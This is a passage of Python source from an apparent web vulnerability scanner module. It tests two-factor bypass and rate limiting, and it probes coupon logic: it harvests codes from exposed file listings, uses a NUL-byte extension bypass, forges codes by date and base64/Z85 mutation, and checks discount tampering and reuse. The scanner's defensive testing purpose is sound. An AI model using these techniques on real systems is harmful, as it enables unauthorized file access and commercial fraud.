                    f"POST {eps['verify'].path} correct code -> "
                    f"HTTP {rate_correct_status}"),
                url=eps["verify"].url,
                remediation="Rate-limit and lock out second-factor "
                            "verify attempts per account/tmpToken "
                            "(e.g. 5 failures), with alerting.",
                cwe="CWE-308",
                check_id="two_factor_rate_limit_absent",
                validator="two_factor_enrollment_differential",
                request={"method": "POST", "url": eps["verify"].url,
                         "attempts": 10},
                response={"wrong_statuses": rate_statuses,
                          "correct_status": rate_correct_status,
                          "disable_status": disable_status},
                delta="10 wrong codes, no throttling, correct accepted",
                confidence="LIKELY", severity=Severity.MEDIUM)
        if not bypass:
            return
        titles = {
            "not_enforced": "Two-factor authentication not enforced at login",
            "verify_accepts_empty":
                "Two-factor verify accepts an empty code",
            "verify_accepts_wrong":
                "Two-factor verify accepts a wrong code",
            "setup_token_as_tmp":
                "Two-factor verify accepts a setup token as tmpToken",
            "full_token_as_tmp":
                "Two-factor verify accepts a full session token as tmpToken",
        }
        self._proof_finding(
            title=f"{titles[bypass]}: {eps['setup'].path}",
            description=(
                "2FA was enrolled and confirmed on a disposable "
                "account (TOTP secret used in-memory only, never "
                "stored). A fresh password login then "
                + ("issued a full session token that accessed the "
                   "profile without any second factor."
                   if bypass == "not_enforced" else
                   "completed the second-factor step with an "
                   f"{bypass.rsplit('_', 1)[-1]} code.")
                + f" 2FA was disabled afterwards (HTTP {disable_status})."),
            evidence=(
                f"POST {eps['setup'].path} enroll+confirm -> enabled\n"
                f"POST {login.path} fresh login -> "
                + ("full token, profile HTTP 200"
                   if bypass == "not_enforced" else
                   f"tmpToken; verify statuses {verify_statuses}")
                + f"\nPOST disable -> HTTP {disable_status}"),
            url=eps["setup"].url,
            remediation="Require a valid TOTP/recovery code before "
                        "issuing a full session; reject empty/wrong "
                        "codes and rate-limit verify attempts.",
            cwe="CWE-308", check_id="two_factor_bypass",
            validator="two_factor_enrollment_differential",
            request={"method": "POST", "url": login.url,
                     "identity": "disposable account with 2FA enabled"},
            response={"bypass": bypass,
                      "verify_statuses": verify_statuses,
                      "disable_status": disable_status},
            delta=f"2FA bypass class: {bypass}",
            severity=Severity.CRITICAL)

    async def _login_isolated(self, login, username, password, email):
        timeout = aiohttp.ClientTimeout(
            total=min(float(getattr(self._settings, "timeout", 15) or 15),
                      15.0))
        async with aiohttp.ClientSession(trust_env=True, 
                cookie_jar=aiohttp.CookieJar(unsafe=True),
                trace_configs=aiohttp_trace_configs(), timeout=timeout,
                connector=lab_connector(),
                headers=self._anon_headers()) as session:
            return await self._login_full(
                session, login, username, password, email)

    # -- Coupon / business logic ----------------------------------------------
    def _coupon_finding_urls(self) -> List[str]:
        """Same-origin exposed-file URLs from coupon findings."""
        urls: List[str] = []
        target = self._get_target_url() or ""
        netloc = urlparse(target).netloc.lower()
        if self._recon is not None:
            for sr in getattr(self._recon, "scan_results", []) or []:
                for f in getattr(sr, "findings", []) or []:
                    blob = " ".join([
                        str(getattr(f, "title", "") or ""),
                        str(getattr(f, "url", "") or ""),
                        str(getattr(f, "evidence", "") or "")])
                    if "coupon" not in blob.lower():
                        continue
                    url = str(getattr(f, "url", "") or "")
                    p = urlparse(url)
                    if p.scheme in ("http", "https") \
                            and p.netloc.lower() == netloc \
                            and "{" not in url and "/:" not in url \
                            and url not in urls:
                        urls.append(url)
        return urls[:3]

    def _coupon_dir_urls(self) -> List[str]:
        """Discovered file-directory URLs (ordering-realistic source).

        auth_flow runs before cold_proof, so no exposed-file finding
        exists in recon yet; discovery only carries directory
        endpoints such as ``/ftp/`` and siblings under it (e.g.
        ``/ftp/legal.md``). Derive the directory prefix from any
        same-origin discovered URL containing a file-directory
        segment. Never invents a path discovery did not surface.
        """
        urls: List[str] = []
        target = self._get_target_url() or ""
        netloc = urlparse(target).netloc.lower()
        file_segs = {"ftp", "files", "file", "uploads", "upload",
                     "downloads", "download"}
        if self._recon is not None:
            for sr in getattr(self._recon, "scan_results", []) or []:
                for f in getattr(sr, "findings", []) or []:
                    url = str(getattr(f, "url", "") or "")
                    p = urlparse(url)
                    if p.scheme not in ("http", "https") \
                            or p.netloc.lower() != netloc \
                            or "{" in url or "/:" in url:
                        continue
                    segs = [s for s in p.path.split("/") if s]
                    for i, seg in enumerate(segs):
                        if seg.lower() in file_segs:
                            dir_url = (f"{p.scheme}://{p.netloc}/"
                                       + "/".join(segs[:i + 1]) + "/")
                            if dir_url not in urls:
                                urls.append(dir_url)
                            break
        return urls[:3]

    async def _harvest_coupon_dir(self, session, dir_url, add) -> None:
        """Codes from coupon-named files in a discovered listing.

        Bounded: one listing GET per directory, at most three
        coupon/discount/promo/voucher-named files, and -- only when
        a listed file is blocked directly -- the classic extension
        allowlist bypass (NUL + an extension the listing itself
        shows is served, single- then double-encoded), mirroring
        cold_proof. Codes are read verbatim, never guessed.
        """
        status, _, body = await self._req(
            session, "GET", dir_url, headers=self._anon_headers())
        if status != 200 or not body:
            return
        dir_path = urlparse(dir_url).path.rstrip("/") + "/"
        files: List[str] = []
        exts: List[str] = []
        for href in re.findall(r'href=["\']([^"\']+)["\']', body):
            # serve-index emits origin-relative hrefs without the
            # leading slash ("ftp/file.md"); plain relative hrefs
            # resolve against the directory. Keep whichever lands
            # directly inside the listed directory.
            full = urljoin(dir_url, href)
            alt = urljoin(dir_url, "/" + href.lstrip("/"))
            for cand in (full, alt):
                cp = urlparse(cand)
                if cp.path.startswith(dir_path) and \
                        "/" not in cp.path[len(dir_path):]:
                    full = cand
                    break
            p = urlparse(full)
            if p.netloc.lower() != urlparse(dir_url).netloc.lower() \
                    or not p.path.startswith(dir_path):
                continue
            name = p.path[len(dir_path):]
            if not name or "/" in name or name in ("..", "."):
                continue
            if "." in name:
                exts.append("." + name.rsplit(".", 1)[-1].lower())
            if re.search(r"coupon|discount|promo|voucher", name,
                         re.IGNORECASE) and full not in files:
                files.append(full)
        allowed = [e for e in (".md", ".txt") if e in exts] or [".md"]
        for file_url in files[:3]:
            status, _, body = await self._req(
                session, "GET", file_url, headers=self._anon_headers())
            if not (status == 200 and body.strip()
                    and "<html" not in body[:512].lower()):
                if status not in (400, 401, 403, 404):
                    continue
                body = ""
                for ext in allowed:
                    for suffix in (quote("\x00" + ext, safe=""),
                                   "%2500" + ext):
                        b_status, _, b_body = await self._req(
                            session, "GET", file_url + suffix,
                            headers=self._anon_headers())
                        if b_status == 200 and b_body.strip() and \
                                "<html" not in b_body[:512].lower():
                            body = b_body
                            break
                    if body:
                        break
            for line in body.splitlines()[:64]:
                add(line)

    async def _harvest_coupon_codes(self, session=None) -> List[str]:
        """Coupon-like codes already observed in recon findings.

        Codes are never guessed: only tokens present in exposed-file
        findings / captured evidence mentioning coupons are tried,
        plus structured transforms (date/base64/Z85) of those tokens.
        Finding evidence often carries only a truncated snippet, so
        when a session is available the exposed file itself is
        fetched (same-origin, already proven downloadable by recon)
        and its lines are taken as codes verbatim -- punctuation
        included, since encoded codes use it.
        """
        codes: List[str] = []
        seen = set()

        def add(code: str) -> None:
            code = (code or "").strip()
            if 6 <= len(code) <= 64 and " " not in code \
                    and code not in seen:
                seen.add(code)
                codes.append(code)

        if session is not None:
            for url in self._coupon_finding_urls():
                status, _, body = await self._req(
                    session, "GET", url, headers=self._anon_headers())
                if status != 200 or not body or "<html" in body[:512].lower():
                    continue
                for line in body.splitlines()[:64]:
                    add(line)
            # Ordering: auth_flow runs before cold_proof, so the
            # exposed coupon file may not be a finding yet; harvest
            # from discovered file-directory listings instead.
            for dir_url in self._coupon_dir_urls():
                await self._harvest_coupon_dir(session, dir_url, add)
        texts: List[str] = []
        if self._recon is not None:
            for sr in getattr(self._recon, "scan_results", []) or []:
                for f in getattr(sr, "findings", []) or []:
                    blob = " ".join([
                        str(getattr(f, "title", "") or ""),
                        str(getattr(f, "url", "") or ""),
                        str(getattr(f, "evidence", "") or ""),
                        json.dumps(getattr(f, "metadata", {}) or {},
                                   default=str)[:4000],
                    ])
                    if "coupon" in blob.lower():
                        texts.append(blob)
        for text in texts:
            for token in re.findall(r"[A-Za-z0-9+/=_-]{6,48}", text):
                low = token.lower()
                if any(k in low for k in (
                        "coupon", "http", "ftp", "bak", "md", "json",
                        "proof", "status", "body", "snippet", "response",
                        "verified", "exposed", "download", "file")):
                    continue
                add(token)
        return codes[:24]

    @staticmethod
    def _coupon_mutations(code: str) -> List[str]:
        """Structured transforms of an observed code.

        Validity is often encoded in the code itself as a date
        (YYYY, MMYY, or MMMYY month-name form), optionally wrapped
        in base64 or Z85. Mutations move that date to the current
        month (exact-month validity windows reject future dates)
        and to future dates, and -- for ``MMMYY-DD`` shapes -- raise
        the encoded discount. Derived only from the observed code;
        nothing is guessed from scratch.
        """
        out: List[str] = []
        now = datetime.now(timezone.utc)
        future_year = str(now.year + 3)
        months = ("JAN", "FEB", "MAR", "APR", "MAY", "JUN", "JUL",
                  "AUG", "SEP", "OCT", "NOV", "DEC")
        current_mmmYY = f"{months[now.month - 1]}{now.year % 100:02d}"

        def date_mutations(text: str) -> List[str]:
            results: List[str] = []
            # MMMYY[-DD]: current month first, then discount raise.
            m = re.search(
                r"(JAN|FEB|MAR|APR|MAY|JUN|JUL|AUG|SEP|OCT|NOV|DEC)"
                r"(\d{2})(-\d{1,3})?", text)
            if m and m.group(0)[:5] != current_mmmYY:
                base = text[:m.start()] + current_mmmYY \
                    + (m.group(3) or "") + text[m.end():]
                results.append(base)
                if m.group(3):
                    results.append(text[:m.start()] + current_mmmYY
                                   + "-99" + text[m.end():])
            mutated = re.sub(r"20\d{2}", future_year, text)
            if mutated != text:
                results.append(mutated)
            m = re.search(r"(?<!\d)(0[1-9]|1[0-2])(2[0-9])(?!\d)", text)
            if m:  # MMYY -> current month, then December future year
                results.append(text[:m.start()]
                               + f"{now.month:02d}{now.year % 100:02d}"
                               + text[m.end():])
                results.append(text[:m.start()] + "12"
                               + future_year[-2:] + text[m.end():])
            return results

        out.extend(date_mutations(code))
        # Z85-structured codes (5 chars -> 4 bytes): decode, mutate,
        # re-encode. Only when the plaintext is printable and a date
        # mutation actually applies.
        if len(code) % 5 == 0 and all(c in _Z85_ALPHABET for c in code):
            try:
                decoded = _z85_decode(code).decode("utf-8")
            except Exception:
                decoded = ""
            if decoded and decoded.isprintable():
                for mutated in date_mutations(decoded):
                    if len(mutated.encode()) % 4 == 0:
                        out.append(_z85_encode(mutated.encode()))
        # Base64-structured codes: decode, mutate date, re-encode.
        padded = code + "=" * (-len(code) % 4)
        for decoder in (base64.b64decode, base64.urlsafe_b64decode):
            try:
                decoded = decoder(padded).decode("utf-8")
            except Exception:
                continue
            if not decoded.isprintable():
                continue
            for mutated in date_mutations(decoded):
                encoded = base64.b64encode(mutated.encode()).decode()
                out.append(encoded)
                out.append(encoded.rstrip("="))
            break
        return [c for c in dict.fromkeys(out) if c != code]

    async def _check_coupon(self, session, endpoints, ident_a,
                            ident_b) -> None:
        from .business import _extract_total
        coupon_ep = basket_ep = None
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if "coupon" in segs and ep.method in ("PUT", "POST", "PATCH"):
                coupon_ep = coupon_ep or ep
            if ep.method == "GET" and ep.path.count("{") == 1 and any(
                    x in ("basket", "cart") for x in segs) and \
                    "coupon" not in segs:
                basket_ep = basket_ep or ep
        if coupon_ep is None or ident_a.get("cart_id") is None:
            return
        auth_a = self._auth_headers(ident_a)

        def coupon_url(bid, code: str) -> str:
            placeholders = re.findall(r"\{[^}]+\}", coupon_ep.url)
            url = coupon_ep.url
            if len(placeholders) >= 2:
                url = url.replace(placeholders[0], quote(str(bid), safe=""),
                                  1)
                url = re.sub(r"\{[^}]+\}", quote(code, safe=""), url,
                             count=1)
            elif len(placeholders) == 1:
                url = url.replace(placeholders[0], quote(code, safe=""), 1)
            return url

        async def basket_total(ident) -> Optional[float]:
            if basket_ep is None or ident.get("cart_id") is None:
                return None
            url = re.sub(r"\{[^}]+\}",
                         quote(str(ident["cart_id"]), safe=""),
                         basket_ep.url, count=1)
            status, _, body = await self._req(
                session, "GET", url, headers=self._auth_headers(ident))
            return _extract_total(body) if status == 200 else None

        def discount_value(body: str) -> Optional[float]:
            try:
                data = json.loads(body or "{}")
            except ValueError:
                return None
            stack = [data]
            while stack:
                cur = stack.pop()
                if isinstance(cur, dict):
                    for k, v in cur.items():
                        if k.lower() in ("discount", "discountamount",
                                         "discount_amount") and \
                                isinstance(v, (int, float)) and v > 0:
                            return float(v)
                        if isinstance(v, (dict, list)):
                            stack.append(v)
                elif isinstance(cur, list):
                    stack.extend(cur)
            return None

        async def apply_code(ident, code: str, extra=None):
            status, _, body = await self._req(
                session, coupon_ep.method,
                coupon_url(ident["cart_id"], code),
                headers=self._auth_headers(ident),
                json_body=extra or {})
            return status, _extract_total(body), body

        total_before = await basket_total(ident_a)
        # Negative control: random code must not discount.
        random_code = "wr-invalid-" + _secrets.token_hex(6)
        rand_status, rand_total, _ = await apply_code(ident_a, random_code)
        total_after_random = await basket_total(ident_a)
        if total_before is not None and total_after_random is not None \
                and total_after_random < total_before - 0.01:
            return  # any code discounts: oracle unreliable for forgery
        codes = await self._harvest_coupon_codes(session)
        forged_code = None
        forged_status = 0
        expired_rejected = False
        for code in codes:
            status, total, apply_body = await apply_code(ident_a, code)
            now_total = await basket_total(ident_a)
            discounted = (
                status in (200, 201)
                and (discount_value(apply_body) is not None
                     or (total is not None and total_before is not None
                         and total < total_before - 0.01)
                     or (now_total is not None
                         and total_before is not None
                         and now_total < total_before - 0.01)))
            if discounted:
                forged_code, forged_status = code, status
                break  # observed code itself still valid (reuse checks)
            expired_rejected = True
            for mutated in self._coupon_mutations(code):
                m_status, m_total, m_body = await apply_code(
                    ident_a, mutated)
                now_total = await basket_total(ident_a)
                if m_status in (200, 201) and (
                        discount_value(m_body) is not None
                        or (m_total is not None and total_before is not None
                            and m_total < total_before - 0.01)
                        or (now_total is not None
                            and total_before is not None
                            and now_total < total_before - 0.01)):
                    forged_code, forged_status = mutated, m_status
                    break
            if forged_code:
                break
        if forged_code is None:
            # Client-side discount tampering with an invalid code.
            t_status, t_total, _ = await apply_code(
                ident_a, random_code,
                extra={"discount": 90, "discountPercentage": 90,
                       "percentage": 90})
            now_total = await basket_total(ident_a)
            if t_status in (200, 201) and total_before is not None and (
                    (t_total is not None and t_total < total_before - 0.01)
                    or (now_total is not None
                        and now_total < total_before - 0.01)):
                self._proof_finding(
                    title=f"Coupon discount tampering (client-supplied "
                          f"discount): {coupon_ep.path}",
                    description=(
                        "Applying an invalid coupon code with "
                        "client-supplied discount fields reduced the "
                        "basket total; the discount amount is trusted "
                        "from the client."),
                    evidence=(
                        f"basket total before={total_before}\n"
                        f"{coupon_ep.method} coupon/<invalid> with "
                        f"discount fields -> HTTP {t_status}, "
                        f"total after={now_total}"),
                    url=coupon_ep.url,
                    remediation="Compute discounts server-side from a "
                                "validated coupon record; ignore "
                                "client-supplied amounts.",
                    cwe="CWE-472", check_id="coupon_discount_tampering",
                    validator="coupon_differential",
                    request={"method": coupon_ep.method,
                             "url": coupon_ep.url},
                    response={"status": t_status,
                              "total_before": total_before,
                              "total_after": now_total},
                    delta="invalid code + discount fields reduced total")
            return
        total_forged = await basket_total(ident_a)
        self._proof_finding(
            title=f"Coupon forgery from expired/observed code: "
                  f"{coupon_ep.path}",
            description=(
                "A coupon code derived from an already-observed "
                "(exposed/expired) code by a structured date transform "
                "was accepted and discounted the disposable basket, "
                "while a random code"
                + (" and the expired original were" if expired_rejected
                   else " was")
                + " rejected. Coupon validity is encoded in the code "
                  "itself rather than validated against a server-side "
                  "ledger. Codes were harvested from observed "
                  "evidence, never guessed."),
            evidence=(
                f"basket total before={total_before}\n"
                f"{coupon_ep.method} coupon/<random> -> "
                f"HTTP {rand_status}\n"
                f"{coupon_ep.method} coupon/<derived> -> "
                f"HTTP {forged_status}, total after={total_forged}"),
            url=coupon_ep.url,
            remediation="Validate coupons against a server-side ledger "
                        "with expiry/redemption state; use unguessable "
                        "codes not encoding discount/date.",
            cwe="CWE-472", check_id="coupon_forgery",
            validator="coupon_differential",
            request={"method": coupon_ep.method, "url": coupon_ep.url,
                     "code": "<derived from observed code, redacted>"},
            response={"random_status": rand_status,
                      "forged_status": forged_status,
                      "total_before": total_before,
                      "total_after": total_forged},
            delta="derived code discounted basket; controls rejected")
        # Stacking: same code again on the same basket.
        stack_status, _, _ = await apply_code(ident_a, forged_code)
        total_stacked = await basket_total(ident_a)
        if stack_status in (200, 201) and total_forged is not None \
                and total_stacked is not None \
                and total_stacked < total_forged - 0.01:
            self._proof_finding(
                title=f"Coupon stacking (same code applied twice): "
                      f"{coupon_ep.path}",
                description=(
                    "Applying the same coupon code a second time to "
                    "the same basket reduced the total again; single "
                    "application is not enforced."),
                evidence=(
                    f"total after first apply={total_forged}\n"
                    f"second apply -> HTTP {stack_status}, "
                    f"total={total_stacked}"),
                url=coupon_ep.url,
                remediation="Track applied coupons per basket/order "
                            "server-side and reject re-application.",
                cwe="CWE-472", check_id="coupon_stacking",
                validator="coupon_differential",
                request={"method": coupon_ep.method,
                         "url": coupon_ep.url},
                response={"status": stack_status,
                          "total_first": total_forged,
                          "total_second": total_stacked},
                delta="second application discounted again")
        # Reuse across accounts.
        if ident_b and ident_b.get("cart_id") is not None:
            b_before = await basket_total(ident_b)
            b_status, b_total, b_body = await apply_code(
                ident_b, forged_code)
            b_after = await basket_total(ident_b)
            # Discount-field oracle counts too: many baskets carry
            # no total field, but the apply response reports the
            # discount percentage directly.
            if b_status in (200, 201) and (
                    discount_value(b_body) is not None
                    or (b_before is not None and (
                        (b_after is not None
                         and b_after < b_before - 0.01)
                        or (b_total is not None
                            and b_total < b_before - 0.01)))):
                self._proof_finding(
                    title=f"Coupon reuse across accounts: {coupon_ep.path}",
                    description=(
                        "The same coupon code discounted a second "
                        "account's basket after use on the first; "
                        "redemption is not tracked per code/account."),
                    evidence=(
                        f"identity B basket total before={b_before}\n"
                        f"apply same code as B -> HTTP {b_status}, "
                        f"total after={b_after}"),
                    url=coupon_ep.url,
                    remediation="Record coupon redemption server-side "
                                "and enforce single use where intended.",
                    cwe="CWE-472", check_id="coupon_reuse_across_accounts",
                    validator="coupon_differential",
                    request={"method": coupon_ep.method,
                             "url": coupon_ep.url},
                    response={"status": b_status,
                              "total_before": b_before,
                              "total_after": b_after},
                    delta="code reused on second account")


async def _refresh(settings) -> bool:
    """Re-authenticate disposable identities; re-register if destroyed."""
    register_url = str(getattr(settings, "auto_auth_register_url", "") or "")
    login_url = str(getattr(settings, "auto_auth_login_url", "") or "")
    if not login_url:
        return False
    profile_url = str(getattr(settings, "auto_auth_profile_url", "") or "")
    reg_params = list(getattr(settings, "auto_auth_register_params", []) or [])
    login_params = list(getattr(settings, "auto_auth_login_params", []) or [])
    timeout = aiohttp.ClientTimeout(
        total=min(float(getattr(settings, "timeout", 15) or 15), 15.0))

    scanner = AuthFlowScanner.__new__(AuthFlowScanner)
    scanner._settings = settings
    scanner._report = None
    scanner._recon = None
    scanner._callback = lambda e: None
    scanner._findings = []
    scanner._anomalies = []
    scanner._anomaly_keys = set()
    scanner._ua_index = 0

    def _session():
        return aiohttp.ClientSession(trust_env=True, 
            cookie_jar=aiohttp.CookieJar(unsafe=True),
            trace_configs=aiohttp_trace_configs(), timeout=timeout,
            connector=lab_connector(),
            headers=scanner._anon_headers())

    # Probe first: a live session needs no re-login (avoids lockouts).
    if profile_url and getattr(settings, "identity_a_token", ""):
        async with _session() as session:
            status, _, _ = await scanner._req(
                session, "GET", profile_url,
                headers={**scanner._anon_headers(),
                         **scanner._bearer(settings.identity_a_token)})
            if status == 200:
                return True
    login_ep = _Endpoint("POST", login_url, login_params)
    register_ep = _Endpoint("POST", register_url, reg_params) if register_url else None
    ok = True
    for label in ("a", "b"):
        username = str(getattr(settings, f"auto_auth_{label}_username", "") or "")
        password = str(getattr(settings, f"auto_auth_{label}_password", "") or "")
        if not username:
            continue
        # Fresh cookie jar per identity: logging B in while presenting
        # A's session cookie can rotate/invalidate A's session
        # (session-fixation protection), leaving downstream scanners
        # with a dead identity A.
        async with _session() as session:
            token = await scanner._login(session, login_ep, username, password)
            if not token and register_ep is not None:
                ident = await scanner._register_and_login(session, register_ep, login_ep)
                if ident:
                    old_username = username
                    username, password, token = (ident["username"],
                                                 ident["password"], ident["token"])
                    setattr(settings, f"auto_auth_{label}_username", username)
                    setattr(settings, f"auto_auth_{label}_password", password)
                    if label == "a" and \
                            getattr(settings, "auth_test_username", "") == old_username:
                        settings.auth_test_username = username
                        settings.auth_test_password = password
            if token:
                if token.lower().startswith("cookie:"):
                    cookie = token.split(":", 1)[1].strip()
                    setattr(settings, f"identity_{label}_cookie", cookie)
                    setattr(settings, f"identity_{label}_token", "")
                    if label == "a":
                        settings.auth_cookie = cookie
                else:
                    setattr(settings, f"identity_{label}_token", token)
                    if label == "a":
                        settings.auth_token = token
            else:
                ok = False
    return ok


def refresh_auto_session(settings) -> bool:
    """Worker hook: keep the disposable session alive across scanners.

    No-op unless auth_flow bootstrapped disposable identities. Probes
    the profile endpoint first; re-logs in on invalidation and
    re-registers a fresh disposable account if a probe destroyed it.
    """
    if not getattr(settings, "auto_auth_flow", False):
        return False
    # Seeded victim-only bootstrap: identities are the operator's, so
    # there is no disposable session to refresh (and never re-register
    # over a supplied identity).
    if not (getattr(settings, "auto_auth_a_username", "")
            or getattr(settings, "auto_auth_b_username", "")):
        return False
    try:
        return bool(run_coro_sync(_refresh(settings)))
    except Exception:
        return False
